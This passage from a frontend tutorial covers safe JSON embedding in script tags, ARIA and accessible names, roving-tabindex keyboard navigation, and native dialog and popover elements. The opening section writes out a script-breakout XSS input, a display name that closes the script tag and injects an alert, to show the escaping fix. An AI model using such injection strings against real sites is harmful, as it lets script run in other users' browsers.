Scenario: Server-side HTML embeds initial JSON state inside `<script id="boot-data" type="application/json">`. A user sets their display name to `"</script><script>alert(1)</script>"`.
Show why raw `JSON.stringify()` gets hijacked by the HTML5 raw-text tokenizer and write the exact serializer fix.
```

#### 1. Baseline: Unescaped `JSON.stringify(state)` Inside `<script>` **Tokenizer Breakout XSS**

The HTML5 `RAWTEXT` / `script data` tokenizer closes `<script>` immediately on the character sequence `</script`, completely unaware of JSON double quotes!

```javascript
const userState = { name: "</script><script>console.log('XSS')</script>" };
// DANGEROUS: raw "</script>" breaks out of <script type="application/json"> in HTML!
const unsafePayload = JSON.stringify(userState);
console.log(unsafePayload.includes("</script>")); // true
```

#### 2. Optimal: Escape `<` as `\u003c` Before Embedding in HTML `<script>` **100% JSON-Valid + Tokenizer-Safe**

In JSON, `"\u003c/script>"` parses back via `JSON.parse()` to the exact character string `"</script>"`, while never presenting the literal `</script` byte sequence to the HTML tokenizer!

```javascript
function serializeForHtmlScript(data) {
    return JSON.stringify(data).replace(/</g, "\\u003c");
}

const userState = { name: "</script><script>console.log('XSS')</script>" };
const safePayload = serializeForHtmlScript(userState);

console.log(safePayload.includes("</script>")); // false
console.log(JSON.parse(safePayload).name === userState.name); // true
```

---

<a id="18-accessibility-tree-aria-and-wcag"></a>

## 18. The Accessibility Tree, ARIA Rules & WCAG Semantics

### Theory

- **First Rule of ARIA** `Use Native HTML First!` <!-- great -->
- **ARIA Adds Keyboard JS?** `NO (Zero Behaviour!)` <!-- bad -->
- **Highest Name Precedence** `aria-labelledby` <!-- great -->
- **Toast Live Region** `aria-live="polite"` <!-- good -->

Alongside the visual Render Tree, every browser builds an **Accessibility Tree** exposed to operating-system APIs (macOS NSAccessibility / VoiceOver, Windows UI Automation / NVDA & JAWS, iOS/Android TalkBack). Every node in that tree exposes four critical properties: **Role** (*what is it?*), **Accessible Name** (*what is it called?*), **State / Properties** (*expanded? checked? disabled? invalid?*), and **Value**.

1. **The Five Rules of ARIA (W3C Official Contract):**
   - **Rule 1:** Never use ARIA if a native HTML element already provides the semantics and behaviour (`<button>` beats `<div role="button">` every time because ARIA **never** adds `Tab` focusability or `Enter`/`Space` keyboard listeners!).
   - **Rule 2:** Do not change native semantics unless strictly unavoidable (never write `<h2 role="button">`; put `<button>` *inside* `<h2>`!).
   - **Rule 3:** Every interactive ARIA control must be operable entirely via keyboard.
   - **Rule 4:** Never apply `role="presentation"` or `aria-hidden="true"` to a **focusable** element (otherwise keyboard `Tab` lands on a ghost control that screen readers stay silent on!).
   - **Rule 5:** Every interactive element must have a non-empty **Accessible Name**.
2. **Accessible Name Computation Order (Highest to Lowest Priority):**
   - `aria-labelledby="id1 id2"` (concatenates referenced elements' text — **even if those elements are `hidden`**, and overrides everything else, including `aria-label`!).
   - `aria-label="..."` (invisible string override; overrides visible inner button text!).
   - Native association (`<label for="...">`, `<img alt="...">`, `<fieldset><legend>`, `<caption>`).
   - Element's own inner text content (for roles allowing name-from-content, like `button` or `link`) + CSS `::before`/`::after` generated `content` text!
   - Fallback `title` attribute (unreliable on touch and voice control — never rely on `title` as primary label).
3. **Dynamic State & Live Regions:**
   - **Disclosure & Menus:** `aria-expanded="false" | "true"` + `aria-controls="panel-id"` announces open/closed toggle state; `aria-pressed="false" | "true"` marks stateful toggle buttons (Mute / Unmute); `aria-current="page"` marks the active link in navigation.
   - **Asynchronous Announcements (`aria-live`):** Screen readers do not automatically read DOM insertions outside focus unless inside a **pre-existing** live container! Use `role="status"` / `aria-live="polite"` for non-urgent toasts (*"3 results found"*, waits until current speech finishes) and `role="alert"` / `aria-live="assertive"` sparingly for urgent errors (*"Session expiring in 30s"*, interrupts speech immediately).

```text
Example 1: W3C Accessible Name Computation Precedence Ladder

  1. aria-labelledby="hdr close-txt"   (HIGHEST — wins even over aria-label and visible text!)
           |
  2. aria-label="Close modal"          (Wins over visible inner text, e.g. overrides "×" glyph)
           |
  3. Native <label for> / alt="..."    (Standard visible HTML association)
           |
  4. Visible inner text (+ ::before)   (<button>Save Draft</button> -> "Save Draft")
           |
  5. title="..."                       (LOWEST last-resort fallback)
```

> **Analogy** 🎙️
>
> **Picture it — radio sportscaster booth**
>
> Sighted users watch the stadium field (the Render Tree). Screen reader users listen to the **play-by-play radio announcer** (the Accessibility Tree). Adding `role="button"` to a `<div>` tells the announcer *"call #14 a quarterback"* — it does **not** teach #14 how to throw a pass (keyboard focus and `Space`/`Enter` handlers). And `aria-live="polite"` hands a sticky note to the announcer so they read the score update at the end of their sentence without yanking the microphone away mid-word.

> **Interactive animation:** `t18-a11y-tree`

```javascript
// Simplified W3C Accessible Name Computation priority resolver
function computeAccName(node, idTextMap = {}) {
    if (node.ariaLabelledby) {
        return node.ariaLabelledby
            .split(/\s+/)
            .map((id) => idTextMap[id] || "")
            .filter(Boolean)
            .join(" ");
    }
    if (node.ariaLabel) return node.ariaLabel;
    if (node.nativeLabel) return node.nativeLabel;
    if (node.textContent) return node.textContent.trim();
    return node.title || "";
}

// aria-labelledby beats both aria-label and inner "×" glyph, joining multiple IDs!
console.log(
    computeAccName(
        { ariaLabelledby: "hdr action", ariaLabel: "Ignored", textContent: "×" },
        { hdr: "Billing Plan", action: "Close" }
    )
); // Billing Plan Close
```

- **Strength — Voice Control compatibility (`Label in Name`, WCAG 2.5.3).** When a button shows visible text `"Upgrade"`, keeping `"Upgrade"` at the start of any `aria-label="Upgrade to Pro"` ensures Dragon/iOS Voice Control users who say *"Click Upgrade"* still match the button!
- **Weakness — Injecting `<div aria-live="polite">Saved!</div>` dynamically often stays silent!** Screen readers must register the empty `<div role="status" aria-live="polite"></div>` container in the DOM *before* text is injected into it.

> **Warning**
>
> Never put `aria-hidden="true"` on a modal backdrop container that still holds focusable buttons, and never put `aria-label` on a plain `<div>` or `<span>` with no semantic `role` (`aria-label` on `role="generic"` is prohibited/ignored in ARIA 1.2!).

### Questions

1. Fix Three Fatal Accessibility Bugs: Icon-Only Close Button, Focusable `aria-hidden`, and Silent Toast

```text
Scenario: Audit a notification drawer with three production WCAG failures:
  1. `<button class="icon-btn"><svg>...</svg></button>` announces as *"button"* with zero name!
  2. Collapsed drawer hides visually with `opacity: 0` and adds `aria-hidden="true"`, leaving inner links focusable via `Tab` while silenced in VoiceOver!
  3. Toast mounts `<div aria-live="polite">Saved</div>` dynamically and removes it, so NVDA misses the announcement.
```

#### 1. Baseline: Unlabeled SVG Button + Focusable `aria-hidden` + Late-Mounted Live Region **3 WCAG Failures**

Icon button has an empty accessible name, `aria-hidden="true"` violates ARIA Rule 4 on focusable children, and late-mounted `aria-live` fails registration.

```html
<!-- Bug 1: accessible name = "" -->
<button class="icon-btn" type="button"><svg viewBox="0 0 24 24"><path d="M6 6l12 12M18 6L6 18"/></svg></button>

<!-- Bug 2: aria-hidden="true" while <a href> inside remains in keyboard Tab order! -->
<aside class="drawer-closed" aria-hidden="true">
    <a href="/alerts">View Alerts</a>
</aside>
```

```css
.drawer-closed {
    opacity: 0; /* Leaves links in Tab order! */
}
```

#### 2. Optimal: `aria-label` + `aria-hidden="true"` on Decorative SVG + `inert` / `hidden` + Persistent `role="status"` **100% WCAG AA**

Give the `<button>` an explicit `aria-label`, mark decorative `<svg aria-hidden="true">`, use the HTML **`inert`** attribute (or `visibility: hidden` / `display: none`) on closed drawers so focusable children leave both Tab order and the Accessibility Tree together, and keep a persistent empty `role="status"` container in the DOM!

```html
<!-- Fix 1: Button named "Close notifications"; decorative SVG hidden from a11y tree -->
<button class="icon-btn" type="button" aria-label="Close notifications">
    <svg width="18" height="18" viewBox="0 0 24 24" aria-hidden="true" focusable="false">
        <path d="M6 6l12 12M18 6L6 18" stroke="currentColor" stroke-width="2" />
    </svg>
</button>

<!-- Fix 2: `inert` removes subtree from Tab focus, pointer clicks, AND Accessibility Tree simultaneously! -->
<aside class="drawer-closed" inert>
    <a href="/alerts">View Alerts</a>
</aside>

<!-- Fix 3: Persistent pre-mounted live region receives text updates reliably -->
<div id="toast-region" class="sr-live" role="status" aria-live="polite" aria-atomic="true"></div>
<!-- Injecting textContent = "Settings saved" into #toast-region announces reliably in VoiceOver/NVDA/JAWS -->
```

```css
.drawer-closed[inert] {
    opacity: 0;
    visibility: hidden;
    pointer-events: none;
}
```

> **Interactive animation:** `q18-a11y-audit-fixes`

2. Visually-Hidden (`sr-only`) Utility Class vs `display: none`

```text
Scenario: A "Skip to main content" link or screen-reader table column header must be invisible visually until focused, yet remain readable in the Accessibility Tree. Explain why `display: none` and `width: 0; height: 0` fail, and write the standard 1x1 clip-path `.sr-only` utility with `:focus-visible` reveal.
```

#### 1. Baseline: `display: none` or `0x0` Box **Stripped From Screen Readers**

`display: none` and `visibility: hidden` remove the element from the Accessibility Tree completely, and some mobile screen readers skip `0px × 0px` boxes.

```html
<a class="skip-broken" href="#main-content">Skip to main content</a>
```

```css
.skip-broken {
    display: none; /* Completely invisible to screen readers AND unfocusable by Tab! */
}
```

#### 2. Optimal: `1px × 1px` Clipped `.sr-only` That Unclips on `:focus-visible` **Always in A11y Tree + Visible on First Tab**

Clip to a `1×1` overflow box out of flow, then restore full box dimensions when focused via keyboard `Tab`!

```html
<a class="sr-only sr-only-focusable" href="#main-content">Skip to main content</a>
<main id="main-content" tabindex="-1">Main dashboard</main>
<!-- First Tab press on page reveals high-contrast "Skip to main content" pill at top-left! -->
```

```css
.sr-only {
    position: absolute;
    inline-size: 1px;
    block-size: 1px;
    padding: 0;
    margin: -1px;
    overflow: hidden;
    clip-path: inset(50%);
    white-space: nowrap;
    border: 0;
}

.sr-only-focusable:focus,
.sr-only-focusable:focus-visible {
    position: fixed;
    inset: 12px auto auto 12px;
    z-index: 9999;
    inline-size: auto;
    block-size: auto;
    margin: 0;
    padding: 10px 16px;
    overflow: visible;
    clip-path: none;
    background: #2dd4bf;
    color: #042f2e;
    font-weight: 700;
    border-radius: 8px;
}
```

3. WCAG 2.5.3 Label-in-Name Mismatch Bug That Breaks Speech-Recognition Users

```text
Scenario: Five product cards each display a visible `"Buy"` button. To differentiate them for screen readers, a developer adds `aria-label="Purchase Enterprise Plan"` to a button whose visible text says `"Buy"`.
Explain why speech-control users saying *"Click Buy"* suddenly get stuck, and fix the accessible name so BOTH Voice Control and Screen Readers succeed!
```

#### 1. Baseline: `aria-label` Without Visible Text Substring **Fails WCAG 2.5.3 Speech Control**

Because `aria-label` **replaces** visible inner text `"Buy"` with `"Purchase Enterprise Plan"`, `"Buy"` no longer appears anywhere in the Accessible Name!

```html
<article>
    <h3 id="plan-ent">Enterprise Plan</h3>
    <!-- WCAG 2.5.3 FAILURE: visible label is "Buy", but Accessible Name is "Purchase Enterprise Plan" -->
    <button type="button" aria-label="Purchase Enterprise Plan">Buy</button>
</article>
```

```javascript
const visibleText = "Buy";
const accName = "Purchase Enterprise Plan";
console.log(accName.toLowerCase().includes(visibleText.toLowerCase())); // false (WCAG 2.5.3 violation!)
```

#### 2. Optimal: Start Accessible Name With Visible Text via `aria-labelledby` **Passes WCAG 2.5.3 & Context-Rich**

Point `aria-labelledby="buy-ent plan-ent"` so the computed name begins with `"Buy"` (`"Buy Enterprise Plan"`), satisfying both speech recognition (*"Click Buy"*) and screen-reader context!

```html
<article>
    <h3 id="plan-ent">Enterprise Plan</h3>
    <button id="buy-ent" type="button" aria-labelledby="buy-ent plan-ent">Buy</button>
</article>
<!-- Computed Accessible Name: "Buy Enterprise Plan" (starts with visible "Buy"!) -->
```

```javascript
const visibleText = "Buy";
const accName = "Buy Enterprise Plan";
console.log(accName.toLowerCase().startsWith(visibleText.toLowerCase())); // true (WCAG 2.5.3 PASS!)
```

---

<a id="19-keyboard-navigation-and-focus-management"></a>

## 19. Keyboard Navigation, Focus Traps & Roving `tabindex`

### Theory

- **`tabindex="0"`** `Natural DOM Tab Order` <!-- great -->
- **`tabindex="-1"`** `JS `.focus()` Only (Out of Tab)` <!-- great -->
- **`tabindex="1+"` (Positive)** `Hijacks Global Page Order!` <!-- bad -->
- **Composite Widget Pattern** `1 Tab Stop + Arrow Keys` <!-- great -->

Power users, motor-impaired users, switch-device operators, and screen-reader users navigate interfaces primarily via the keyboard. Mastering `tabindex`, composite widget arrow navigation (**Roving `tabindex`**), and modal focus restoration separates amateur widgets from WAI-ARIA Authoring Practices (APG) production quality.

1. **The Three Values of `tabindex`:**
   - **`tabindex="0"`:** Inserts a custom interactive element into the natural **DOM-order** `Tab` sequence (note: native `<button>`, `<a href>`, `<input>`, `<select>`, `<textarea>`, `<summary>` are already `0` implicitly — don't add redundant `tabindex="0"` to them).
   - **`tabindex="-1"`:** Removes the element from sequential `Tab` pressing, while allowing **programmatic `element.focus()`** in JavaScript (ideal for non-active tabs in a tablist, modal containers, or `#main-content` skip-link targets).
   - **`tabindex="1"`, `"2"`, … (NEVER USE!):** Positive integers jump ahead of **every** normal `0` control on the entire page, scrambling logical top-to-bottom reading order.
2. **Roving `tabindex` for Composite Widgets (`role="tablist"`, `role="toolbar"`, `role="radiogroup"`, `role="menubar"`):**
   - If a toolbar has 12 formatting buttons, forcing a keyboard user to press `Tab` 12 times just to reach the editor body is exhausting.
   - Under **Roving `tabindex`**, the entire composite group acts as **one single `Tab` stop**: exactly **one** active item has `tabindex="0"`, and all other items have `tabindex="-1"`.
   - Inside the group, **`ArrowRight`/`ArrowLeft`** (or `ArrowDown`/`ArrowUp`, plus `Home` and `End`) shifts `tabindex="0"` to the next item, sets the previous item to `tabindex="-1"`, and calls `.focus()`. Pressing `Tab` exits the entire toolbar in a single keystroke — and pressing `Shift+Tab` returns directly to whichever item was last active!
3. **Modal Focus Lifecycle (Trap + Escape + Return to Opener):**
   - When a modal opens: remember `const opener = document.activeElement;`, move focus inside the modal, trap `Tab` / `Shift+Tab` (or mark background content `inert` — which `<dialog>.showModal()` does natively!), close on `Escape`, and **restore `opener.focus()`** when the modal closes so focus doesn't drop back to `<body>`!

```text
Example 1: Roving `tabindex` Inside a 4-Tab `role="tablist"`

Initial state (Tab 1 active — pressing Tab once enters Tab 1; pressing Tab again jumps straight to Tabpanel!):
  [ Overview (tabindex="0") ]  [ Metrics (tabindex="-1") ]  [ Logs (tabindex="-1") ]  [ Alerts (tabindex="-1") ]

User presses ArrowRight once:
  [ Overview (tabindex="-1") ] [ Metrics (tabindex="0", focused!) ] [ Logs (tabindex="-1") ] [ Alerts (tabindex="-1") ]
```

> **Analogy** 🎛️
>
> **Picture it — car radio preset dial**
>
> Sequential **`Tab`** jumps between whole dashboard instruments: *Steering Wheel → Radio → Climate Control → Gear Shift* (4 quick stops). Once your hand is on the *Radio* (`role="tablist"`), turning the rotary knob (**`ArrowLeft` / `ArrowRight`**) cycles through 20 stations (`tabindex="0"` roving among presets) without forcing you to step through all 20 stations every time you reach for Climate Control!

> **Interactive animation:** `t19-roving-tabindex`

```javascript
// Pure deterministic Roving Tabindex index transition reducer
function nextRovingIndex(currentIndex, totalItems, key) {
    if (key === "ArrowRight" || key === "ArrowDown") return (currentIndex + 1) % totalItems;
    if (key === "ArrowLeft" || key === "ArrowUp") return (currentIndex - 1 + totalItems) % totalItems;
    if (key === "Home") return 0;
    if (key === "End") return totalItems - 1;
    return currentIndex;
}

console.log(nextRovingIndex(3, 4, "ArrowRight")); // 0  (wraps cleanly from last tab to first)
console.log(nextRovingIndex(0, 4, "ArrowLeft"));  // 3  (wraps cleanly from first tab to last)
console.log(nextRovingIndex(1, 4, "End"));        // 3
```

- **Strength — `inert` attribute replaces 80 lines of fragile manual `Tab`-key focus-trap code.** Marking `<div id="app-root" inert>` while a custom overlay is open disables focus, pointer clicks, and screen-reader traversal across the background in one native attribute.
- **Weakness — Destroying a focused DOM node (e.g. deleting a todo item) drops `document.activeElement` back to `document.body`!** Whenever an action deletes the currently focused item, move `.focus()` explicitly to the next sibling item (or an empty-state heading with `tabindex="-1"`).

> **Interview**
>
> When asked to build an accessible Tabs component in an interview, check off four keyboard & ARIA invariants:
> 1. Container `role="tablist"` wrapping `<button role="tab" aria-selected="true|false" aria-controls="panel-id">`.
> 2. Roving `tabindex` (`0` on selected tab, `-1` on inactive tabs) driven by `ArrowLeft` / `ArrowRight` / `Home` / `End`.
> 3. `<div role="tabpanel" id="panel-id" aria-labelledby="tab-id" tabindex="0">` (with `hidden` on inactive panels).
> 4. Zero positive `tabindex` values anywhere.

### Questions

1. Implement a WAI-ARIA Compliant Roving-`tabindex` Tablist

```text
Scenario: A 3-tab panel ("Overview", "Metrics", "Logs") currently renders three plain `<button>` tabs that all stay in the `Tab` order and ignore `ArrowLeft`/`ArrowRight`/`Home`/`End`.
Upgrade it to the full WAI-ARIA `tablist` + roving `tabindex` pattern.
```

#### 1. Baseline: Uncoordinated Buttons Without `role="tablist"` or Arrow Navigation **3 Separate Tab Stops**

Screen readers fail to announce *"tab, 1 of 3, selected"*, and keyboard users must `Tab` through every inactive tab button to reach the panel content.

```html
<div class="tabs-naive">
    <button type="button">Overview</button>
    <button type="button">Metrics</button>
    <button type="button">Logs</button>
</div>
<div id="panel-0">Cluster overview...</div>
<!-- Defect: 3 Tab stops instead of 1; ArrowRight does nothing; zero tab/tabpanel ARIA linkage -->
```

```css
.tabs-naive {
    display: flex;
    gap: 4px;
}
```

#### 2. Optimal: `role="tablist"` + Roving `tabindex="0" / "-1"` + Wrapped Arrow/Home/End Keys **1 Tab Stop + Full APG Compliance**

Only the active `role="tab"` carries `tabindex="0"` and `aria-selected="true"`; arrow keys wrap smoothly and move focus + selection together.

```html
<div class="tablist" role="tablist" aria-label="Service telemetry">
    <button id="tab-overview" role="tab" type="button" aria-selected="true" aria-controls="panel-overview" tabindex="0">
        Overview
    </button>
    <button id="tab-metrics" role="tab" type="button" aria-selected="false" aria-controls="panel-metrics" tabindex="-1">
        Metrics
    </button>
    <button id="tab-logs" role="tab" type="button" aria-selected="false" aria-controls="panel-logs" tabindex="-1">
        Logs
    </button>
</div>

<section id="panel-overview" role="tabpanel" aria-labelledby="tab-overview" tabindex="0">Cluster overview...</section>
<section id="panel-metrics" role="tabpanel" aria-labelledby="tab-metrics" tabindex="0" hidden>P99 latency...</section>
<section id="panel-logs" role="tabpanel" aria-labelledby="tab-logs" tabindex="0" hidden>Streamed logs...</section>
```

```css
[role="tablist"] {
    display: flex;
    gap: 4px;
    border-bottom: 1px solid #28303a;
}

[role="tab"] {
    padding: 8px 14px;
    border: 0;
    border-bottom: 2px solid transparent;
    background: transparent;
    color: #94a3b8;
}

[role="tab"][aria-selected="true"] {
    color: #2dd4bf;
    border-bottom-color: #2dd4bf;
}

[role="tab"]:focus-visible {
    outline: 2px solid #2dd4bf;
    outline-offset: -2px;
}
```

```javascript
// Pure roving-tabindex state transition verifying tabindex + aria-selected + hidden invariants
function computeTabStates(tabIds, currentIdx, key) {
    const keys = { ArrowRight: 1, ArrowLeft: -1 };
    let next = currentIdx;
    if (key in keys) next = (currentIdx + keys[key] + tabIds.length) % tabIds.length;
    else if (key === "Home") next = 0;
    else if (key === "End") next = tabIds.length - 1;

    return tabIds.map((id, idx) => ({
        id,
        tabIndex: idx === next ? 0 : -1,
        ariaSelected: idx === next,
        panelHidden: idx !== next,
    }));
}

console.log(JSON.stringify(computeTabStates(["overview", "metrics", "logs"], 0, "ArrowRight")[1]));
// {"id":"metrics","tabIndex":0,"ariaSelected":true,"panelHidden":false}
```

> **Interactive animation:** `q19-tablist-roving`

2. Fix Focus Loss to `document.body` When Deleting an Item From a List

```text
Scenario: Users manage API keys in a list where each row has a "Revoke" button. Pressing `Enter` on "Revoke" removes that `<li>` from the DOM.
Bug: Immediately after deletion, `document.activeElement` resets to `<body>`, forcing keyboard users to press `Tab` 25 times from the top header to reach the next API key!
Design the deterministic post-delete focus recovery algorithm.
```

#### 1. Baseline: Remove `<li>` Without Re-homing Focus **Focus Drops to `<body>`**

Removing the currently focused button from the DOM leaves the browser with no active focus target, resetting focus to the top of the document.

```javascript
function nextFocusAfterDeleteNaive() {
    // Naive removal does nothing -> browser resets activeElement to document.body!
    return "document.body";
}
console.log(nextFocusAfterDeleteNaive()); // document.body
```

#### 2. Optimal: Focus Next Sibling Action → Else Previous Sibling → Else List Heading (`tabindex="-1"`) **Zero Focus Drop**

Before or immediately after removing index `i` from `items`: if items remain, focus `Math.min(i, remaining.length - 1)`'s action button; if the list is now empty, focus the section's empty-state message or heading (`tabindex="-1"`).

```html
<section aria-labelledby="keys-heading">
    <h2 id="keys-heading" tabindex="-1">Active API Keys</h2>
    <ul class="key-list">
        <li><code>pk_live_01</code> <button type="button" data-revoke="0">Revoke</button></li>
        <li><code>pk_live_02</code> <button type="button" data-revoke="1">Revoke</button></li>
    </ul>
</section>
```

```javascript
// Deterministic focus target selector after deleting index `deletedIdx`
function pickPostDeleteFocus(remainingButtonIds, deletedIdx, fallbackHeadingId) {
    if (remainingButtonIds.length === 0) return fallbackHeadingId;
    const targetIdx = Math.min(deletedIdx, remainingButtonIds.length - 1);
    return remainingButtonIds[targetIdx];
}

// Deleting middle item (idx 1) from 3 items -> focuses new idx 1 ("revoke-2")
console.log(pickPostDeleteFocus(["revoke-0", "revoke-2"], 1, "keys-heading")); // revoke-2
// Deleting last remaining item -> focuses "keys-heading" instead of falling to <body>!
console.log(pickPostDeleteFocus([], 0, "keys-heading")); // keys-heading
```

3. Prevent Fixed Sticky Header From Covering Focused Anchors (`scroll-margin-top` / `scroll-padding-top`)

```text
Scenario: Your site has a `position: fixed; height: 64px` top navbar. When a keyboard user tabs to an off-screen button or clicks `<a href="#billing">`, the browser scrolls `#billing` to `y = 0` — hiding it directly underneath the opaque `64px` navbar!
Fix both anchor jumps and keyboard Tab auto-scrolling in pure CSS.
```

#### 1. Baseline: Uncompensated `64px` Fixed Header **Focused Controls Obscured (Fails WCAG 2.4.11)**

WCAG 2.2 Success Criterion **2.4.11 (Focus Not Obscured)** fails whenever a sticky/fixed bar covers a newly focused element.

```html
<header class="fixed-nav">Top Bar (64px)</header>
<main>
    <h2 id="billing">Billing Settings</h2>
    <button type="button">Update Card</button>
</main>
<!-- Clicking #billing scrolls h2 to y=0, completely hidden behind .fixed-nav! -->
```

```css
.fixed-nav {
    position: fixed;
    inset: 0 0 auto 0;
    block-size: 64px;
}
```

#### 2. Optimal: `scroll-padding-top` on `html` **Clears Fixed Header on Anchors & Keyboard Tab**

Setting `scroll-padding-top: 80px` (`64px` header + `16px` breathing room) on `html` offsets **both** `#hash` navigation jumps **and** browser auto-scroll when keyboard `Tab` focuses off-screen controls!

```html
<header class="fixed-nav">Top Bar (64px)</header>
<main class="page-main">
    <h2 id="billing">Billing Settings</h2>
    <button type="button">Update Card</button>
</main>
<!-- Clicking #billing or Tabbing to Update Card stops 80px below viewport top (16px clear of navbar!) -->
```

```css
:root {
    --header-h: 64px;
    scroll-padding-top: calc(var(--header-h) + 16px);
}

.fixed-nav {
    position: fixed;
    inset: 0 0 auto 0;
    block-size: var(--header-h);
}

.page-main {
    padding-block-start: var(--header-h);
}
```

---

<a id="20-native-dialog-popover-and-details"></a>

## 20. Native Interactive Elements: `<dialog>`, Popover API & `<details>`

### Theory

- **Top Layer Escapes `z-index`?** `Yes (Above Any z-index!)` <!-- great -->
- **Top Layer Escapes `overflow: hidden`?** `Yes!` <!-- great -->
- **`dialog.showModal()` Background** `Auto-Inert + ::backdrop` <!-- great -->
- **`popover="auto"` Light Dismiss** `Click-Outside + Escape Free` <!-- great -->

For two decades, building modals, dropdown menus, tooltips, and accordions required portal libraries, fragile `z-index: 999999` wars, click-outside listeners, and custom focus traps. Modern HTML replaces nearly all of that boilerplate with three native primitives backed by the browser's **Top Layer**.

1. **The Browser Top Layer (`<dialog>` Modal & `[popover]`):**
   - The **Top Layer** is a special rendering plane painted **above the entire document tree** — completely immune to ancestor `overflow: hidden`, ancestor `transform` containing blocks, and ancestor `z-index` stacking contexts!
   - Multiple elements promoted to the Top Layer stack in **last-opened-on-top** order, each accompanied by its own stylable `::backdrop` pseudo-element.
2. **Modal vs Non-Modal `<dialog>`:**
   - **`dialog.showModal()` (Modal):** Promotes `<dialog>` to the **Top Layer**, renders `dialog::backdrop`, makes the entire background document **`inert`** automatically (trapping `Tab` focus and screen readers inside the dialog), closes on `Escape` (firing `cancel` then `close`), and restores focus to the opener button when closed! Inside the dialog, `<form method="dialog">` submits a button's `value` into `dialog.returnValue` and closes the dialog with **zero JavaScript**!
   - **`dialog.show()` (Non-Modal):** Opens in normal flow/stacking context (not Top Layer, no backdrop, background remains interactive).
3. **The Popover API (`popover="auto"` vs `popover="manual"`, Zero JS Needed!):**
   - `<button popovertarget="menu-1">Options</button>` + `<div id="menu-1" popover>…</div>` promotes `#menu-1` to the **Top Layer** on click with **zero JavaScript**!
   - **`popover="auto"` (default):** Provides free **light dismiss** (clicking outside or pressing `Escape` closes it) and auto-closes sibling non-nested `auto` popovers so two menus don't collide on screen.
   - **`popover="manual"`:** Requires explicit toggle/hide button (`popovertargetaction="hide"`) or `.hidePopover()`, allowing multiple persistent toasts/inspectors to stay open together.
4. **Exclusive Native Accordions (`<details name="faq">` + `<summary>`):**
   - `<details>` toggles open/closed natively on click, `Enter`, and `Space`, and reveals automatically on browser Find-in-Page!
   - Giving multiple `<details name="pricing-faq">` blocks the **same `name` attribute** creates a mutually exclusive accordion group (opening one automatically closes the previously open sibling in pure HTML!).

```text
Example 1: Why the Browser Top Layer Defeats `overflow: hidden` and `z-index: 999999`

Normal Document Tree:
  ├── <header style="position: fixed; z-index: 999999">   (stuck inside document root stacking context)
  └── <div class="card" style="overflow: hidden; transform: scale(1)">
        └── <div id="tip" popover>Top-Layer Popover</div> (teleports visually to Top Layer!)

Paint Order (bottom -> top):
  1. Document tree (including z-index: 999999 header & overflow: hidden card)
  2. Top Layer [0]: <dialog open> ::backdrop + dialog box
  3. Top Layer [1]: #tip[popover]:popover-open  <-- paints cleanly ABOVE header AND outside card clip!
```

> **Analogy** 🚁
>
> **Picture it — helicopter airlift vs skyscraper elevator**
>
> Fighting `z-index: 99999` inside a nested card is riding an interior elevator inside a 10-story building while trying to rise above a 50-story tower across the street — your elevator stops at *your* building's roof (`stacking context`). Promoting `<dialog>` or `[popover]` to the **Top Layer** lifts it into the airspace *above the entire city skyline*, completely unaffected by whichever building it launched from.

> **Interactive animation:** `t20-top-layer-primitives`

```javascript
// Exact browser Top Layer vs document z-index hit-test precedence
function topLayerHitWinner(layers) {
    const topLayer = layers.filter((l) => l.inTopLayer);
    if (topLayer.length > 0) {
        // Last element promoted to Top Layer ALWAYS paints above any document z-index!
        return topLayer[topLayer.length - 1].name;
    }
    return [...layers].sort((a, b) => b.zIndex - a.zIndex)[0].name;
}

console.log(
    topLayerHitWinner([
        { name: "legacy-sticky-header", zIndex: 999999, inTopLayer: false },
        { name: "confirm-dialog", zIndex: 0, inTopLayer: true },
        { name: "help-popover", zIndex: 0, inTopLayer: true },
    ])
); // help-popover
```

- **Strength — `<form method="dialog">` + `showModal()` eliminates 90% of custom modal bugs.** Focus trap, background `inert`, `Escape` handling, `::backdrop`, and opener focus restoration are handled in native C++ browser code.
- **Weakness — Setting `dialog { display: flex; }` unconditionally makes closed `<dialog>` elements permanently visible!** Always scope layout display overrides to **`dialog[open] { display: flex; }`** (and `[popover]:popover-open { display: grid; }`) so closed elements keep their User-Agent `display: none`!

> **Warning**
>
> Never write `.my-dialog { display: grid; }` without `[open]`! Because author CSS beats the User-Agent rule `dialog:not([open]) { display: none; }`, an unscoped `display: grid` forces the closed dialog onto the screen permanently even before `.showModal()` is called!

### Questions

1. Build a Destructive-Action Confirmation Modal With `<dialog>` + `<form method="dialog">` (Avoiding the `display: flex` Trap!)

```text
Scenario: Replace a 200-line custom React/JS portal modal (which suffers from background Tab leaks and clipped `overflow: hidden` parents) with a native `<dialog>` confirmation modal that returns `"confirm"` or `"cancel"`, dims the screen via `::backdrop`, and stays hidden when closed.
```

#### 1. Baseline: Unscoped `dialog { display: flex }` or Custom `z-index` Div **Closed Dialog Visible / Focus Leak**

Custom `<div class="modal">` leaks `Tab` focus into background links without manual focus traps, and unscoped `dialog { display: flex }` breaks closed hiding.

```html
<!-- Buggy CSS pairing: unscoped display: flex overrides dialog:not([open]) { display: none }! -->
<dialog class="confirm-dialog-bug">
    <p>Delete production database?</p>
</dialog>
<!-- Defect: Dialog renders visibly on page load even without [open] attribute! -->
```

```css
.confirm-dialog-bug {
    display: flex; /* BUG: overrides UA display: none when closed! */
}
```

#### 2. Optimal: `<dialog>` + `dialog[open]` Scoped Layout + `<form method="dialog">` **Top Layer + Auto Focus Trap**

Scope `display: grid` to `dialog[open]`, style `dialog::backdrop`, and use `<form method="dialog">` buttons whose `value` populates `dialog.returnValue` natively.

```html
<button id="delete-trigger" type="button">Delete Cluster</button>

<dialog id="confirm-delete" class="confirm-dialog" aria-labelledby="dlg-title">
    <form method="dialog" class="dialog-form">
        <h2 id="dlg-title">Delete production cluster?</h2>
        <p>All persistent volumes in <code>eu-west-1</code> will be permanently destroyed.</p>
        <div class="dialog-actions">
            <button type="submit" value="cancel" autofocus>Cancel</button>
            <button class="btn-danger" type="submit" value="delete">Delete Cluster</button>
        </div>
    </form>
</dialog>
<!-- showModal() promotes to Top Layer, traps Tab, closes on Escape, and sets returnValue="delete"|"cancel" -->
```

```css
.confirm-dialog[open] {
    display: grid;
    max-inline-size: min(92vw, 28rem);
    padding: 1.5rem;
    border: 1px solid #28303a;
    border-radius: 12px;
    background: #11151a;
    color: #e2e8f0;
}

.confirm-dialog::backdrop {
    background: rgb(5 8 12 / 0.72);
    backdrop-filter: blur(4px);
}

.dialog-actions {
    display: flex;
    justify-content: flex-end;
    gap: 10px;
    margin-block-start: 1rem;
}
/* Note: autofocus on "Cancel" prevents accidental Enter key from triggering destructive Delete! */
```

> **Interactive animation:** `q20-dialog-top-layer`

